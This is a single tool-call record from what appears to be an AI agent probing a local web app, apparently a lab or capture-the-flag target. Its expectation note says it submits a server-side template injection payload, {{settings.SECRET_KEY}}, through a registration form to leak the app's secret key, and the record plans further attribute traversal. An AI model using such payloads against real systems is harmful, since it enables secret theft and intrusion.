# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交含{{settings.SECRET_KEY}}的name字段到step1并跟随重定向至step2获取新CSRF与session","directly_call_identifier":"step1_submit_ssti_settings_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=pbM7GAwHl1lMJsoYf4KhT98Wxp27Jpbf","https":"auto","keyword":"csrfmiddlewaretoken","method":"POST","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|Step 2|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"ssti_attr_traverse_submit","op":"doing"}]}
```

